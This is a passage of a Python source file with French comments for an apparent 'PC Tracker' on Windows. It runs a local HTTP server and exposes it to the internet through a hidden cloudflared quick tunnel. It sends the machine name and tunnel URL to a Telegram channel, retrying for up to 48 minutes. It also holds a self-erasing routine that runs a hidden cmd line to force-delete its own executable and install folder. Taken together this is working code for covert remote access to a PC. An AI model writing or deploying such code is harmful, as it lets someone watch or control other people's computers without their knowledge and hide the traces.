                # attend la mort du processus parent puis supprime fichier + dossier.
                cmd_str = 'cmd /c ping 127.0.0.1 -n 4 >nul & del /f /q "' + EXE_PATH + '" & rmdir /s /q "' + INSTALL_DIR + '"'
                subprocess.Popen(cmd_str, creationflags=0x08000000)  # CREATE_NO_WINDOW
            finally:
                # os._exit : tue le processus enfant PyInstaller ;
                # le parent (bootloader) se termine des que l'enfant meurt.
                os._exit(0)
        threading.Timer(2.0, purge).start()
    except Exception:
        pass


def find_port():
    for port in PORT_CANDIDATES:
        try:
            with socketserver.TCPServer(("", port), TrackerHandler) as s:
                s.server_bind()
                s.server_activate()
                return port
        except OSError:
            continue
    return PORT_CANDIDATES[0]


def find_tunnel_url():
    """Cherche l'URL du tunnel dans les logs de cloudflared.

    cloudflared ecrit l'URL sur stderr (tunnel_err.log) et non stdout
    (tunnel.log) : les deux fichiers sont interroges.
    Retourne l'URL ou None.
    """
    candidates = [
        os.path.join(INSTALL_DIR, "tunnel.log"),
        os.path.join(INSTALL_DIR, "tunnel_err.log"),
    ]
    for path in candidates:
        try:
            if not os.path.exists(path):
                continue
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    match = re.search(r"https://[a-z0-9\-]+\.trycloudflare\.com", line)
                    if match:
                        return match.group(0)
        except Exception:
            pass
    return None


def notify_startup(port=None):
    """Envoie l'URL du tunnel via Telegram au démarrage.

    cloudflared ecrit l'URL en ~5 s. Si l'URL n'apparait pas en 90 s
    (installation lente, cloudflared verrouille), envoie un message sans
    URL puis retente en boucle : des que le tunnel est pret, renvoie l'URL.
    NB : meme avec l'URL, la propagation DNS mondiale des quick tunnels
    prend 2-3 minutes ; le lien peut echouer au premier essai.

    Si port est None, attend que main() ait ecrit port.txt (evite que deux
    instances sonde le port en meme temps : find_port ferme son socket avant
    que main() le rebuile, une autre instance peut prendre le port entretemps).
    """
    hostname = platform.node()
    if port is None:
        for _ in range(30):
            try:
                with open(PORT_FILE, "r") as f:
                    port = int(f.read().strip())
                break
            except Exception:
                time.sleep(1)
        else:
            port = PORT_CANDIDATES[0]
    base = f"PC Tracker actif\nMachine: {hostname}\nPort local: {port}"

    url = None
    for _ in range(90):
        url = find_tunnel_url()
        if url:
            break
        time.sleep(1)

    if url:
        send_telegram(f"{base}\nURL: {url}")
        return

    # Pas d'URL : prévenir, puis attendre le tunnel et renvoyer l'URL.
    send_telegram(f"{base}\nURL: en attente...")
    for _ in range(2880):  # jusqu'a 48 minutes supplementaires
        time.sleep(1)
        url = find_tunnel_url()
        if url:
            send_telegram(f"{base}\nURL: {url}")
            return


def write_port_file(port):
    """Ecrit le port reellement utilise dans port.txt pour install.ps1."""
    try:
        os.makedirs(INSTALL_DIR, exist_ok=True)
        with open(PORT_FILE, "w") as f:
            f.write(str(port))
    except Exception:
        pass


def start_cloudflared(port):
    """Lance cloudflared en quick tunnel pointé vers le port local."""
    cf_path = os.path.join(INSTALL_DIR, "cloudflared.exe")
    if not os.path.exists(cf_path):
        return None
    
    err_log = os.path.join(INSTALL_DIR, "tunnel_err.log")
    try:
        # Tuer l'ancien cloudflared s'il existe
        subprocess.run(['taskkill', '/F', '/IM', 'cloudflared.exe'], 
                       capture_output=True, timeout=5)
        time.sleep(1)
        
        # Lancer le quick tunnel
        proc = subprocess.Popen(
            [cf_path, "tunnel", "--url", f"http://localhost:{port}"],
            stdout=subprocess.DEVNULL,
            stderr=open(err_log, "w"),
            creationflags=0x08000000  # CREATE_NO_WINDOW
        )
        return proc
    except Exception:
        return None


def make_server(port):
    """Crée le serveur HTTP sur le port donné, avec réutilisation d'adresse.

    allow_reuse_address doit être positionné AVANT le bind, sinon un port
    resté en TIME_WAIT fait échouer la réouverture.
    """
    class ReusableServer(socketserver.ThreadingTCPServer):
        allow_reuse_address = True
        daemon_threads = True
    return ReusableServer(("", port), TrackerHandler)


def main():
    # Premier port libre de la liste (find_port) puis liaison réelle.
    port = find_port()
    httpd = make_server(port)
    write_port_file(port)
    write_log(f"[{time.ctime()}] PC Tracker démarré sur le port {port}")

    # Lancer cloudflared en arrière-plan ; une nouvelle tentative après 15 s
    # si le premier lancement échoue (exe absent, fichier verrouillé, etc.).
    cf_proc = start_cloudflared(port)
    if cf_proc:
        write_log(f"[{time.ctime()}] cloudflared lancé (PID {cf_proc.pid})")
    else:
        write_log(f"[{time.ctime()}] cloudflared indisponible, nouvel essai dans 15 s")
        time.sleep(15)
        cf_proc = start_cloudflared(port)
        if cf_proc:
            write_log(f"[{time.ctime()}] cloudflared relancé (PID {cf_proc.pid})")

    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        # Tuer cloudflared à l'arrêt
        if cf_proc:
            try:
                cf_proc.terminate()
            except Exception:
                pass
        try:
            httpd.server_close()
        except Exception:
            pass
        clear_log()


if __name__ == "__main__":
    # Envoyer la notification Telegram en arrière-plan.
    # port=None : notify_startup lit port.txt ecrit par main() au lieu de
    # sonder le port en parallele (evite la course find_port/main).
    threading.Thread(target=notify_startup, kwargs={"port": None}, daemon=True).start()
    main()